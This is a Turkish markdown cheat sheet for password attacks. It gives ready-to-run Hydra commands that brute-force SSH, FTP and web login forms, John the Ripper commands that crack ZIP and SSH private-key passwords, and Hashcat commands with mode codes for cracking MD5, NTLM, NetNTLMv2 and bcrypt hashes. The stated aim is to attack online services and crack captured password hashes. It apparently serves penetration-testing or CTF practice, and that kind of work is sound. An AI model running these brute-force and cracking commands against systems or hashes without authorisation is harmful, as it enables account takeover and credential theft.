# 🔑 Parola Saldırıları ve Hash Kırma (Hydra, John, Hashcat)

**Amaç:** Çevrimiçi servislere (SSH, FTP, Web Login) kaba kuvvet saldırısı düzenlemek ve sistemlerden ele geçirilen şifrelenmiş parola özetlerini (Hash) çevrimdışı olarak kırmak.

---

## 1. Çevrimiçi Parola Saldırıları (Hydra)

Ağ üzerindeki servislere wordlist kullanarak kullanıcı adı ve parola denemesi yapar.

```bash
# SSH servisine tek kullanıcı adı (-l) ve parola listesi (-P) ile saldırı
hydra -l <KULLANICI> -P /usr/share/wordlists/rockyou.txt ssh://<HEDEF_IP> -t 4

# FTP servisine kullanıcı listesi (-L) ve parola listesi (-P) ile saldırı
hydra -L users.txt -P passwords.txt ftp://<HEDEF_IP>

# HTTP POST Form (Web Login) saldırısı
hydra -l admin -P /usr/share/wordlists/rockyou.txt <HEDEF_IP> http-post-form "/login.php:user=^USER^&pass=^PASS^:F=Hatalı giriş"
```
*(Not: `F=` başarısız girişte ekranda çıkan hata mesajını, `S=` başarılı girişte çıkan mesajı ifade eder.)*

---

## 2. Hash Türünü Tanıma ve Dosya Şifreleri

Ele geçirilen bir hash'in hangi algoritmayla (MD5, SHA256, NTLM, bcrypt) oluşturulduğunu bilmeden kırma işlemi başlatılamaz.

```bash
# Hash algoritmasını tahmin etme
hash-identifier
# veya
haiti <HASH_METNI>
```

### ZIP ve SSH Anahtarı Parolası Kırma (John the Ripper)
```bash
# Şifreli ZIP dosyasını John'un anlayacağı formata çevirme ve kırma
zip2john gizli.zip > zip.hash
john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash

# Parola korumalı SSH özel anahtarını (id_rsa) kırma
ssh2john id_rsa > ssh.hash
john --wordlist=/usr/share/wordlists/rockyou.txt ssh.hash

# Kırılan parolayı tekrar görüntüleme
john --show zip.hash
```

---

## 3. Yüksek Hızlı GPU/CPU Hash Kırma (Hashcat)

Hashcat, ekran kartı (GPU) gücünü kullanarak saniyede milyonlarca hash deneyebilir. Doğru `-m` (Mod) kodunu vermek zorunludur.

| Hash Türü | Hashcat Mod Kodu (`-m`) | Örnek Kullanım |
| :--- | :--- | :--- |
| **MD5** | `0` | `hashcat -m 0 hash.txt rockyou.txt` |
| **SHA-1** | `100` | `hashcat -m 100 hash.txt rockyou.txt` |
| **SHA-256** | `1400` | `hashcat -m 1400 hash.txt rockyou.txt` |
| **NTLM (Windows)** | `1000` | `hashcat -m 1000 ntlm.txt rockyou.txt` |
| **NetNTLMv2** | `5600` | `hashcat -m 5600 netntlm.txt rockyou.txt` |
| **bcrypt** | `3200` | `hashcat -m 3200 bcrypt.txt rockyou.txt` |

```bash
# Kırılan hash sonucunu ekrana yazdırma
hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt --show
```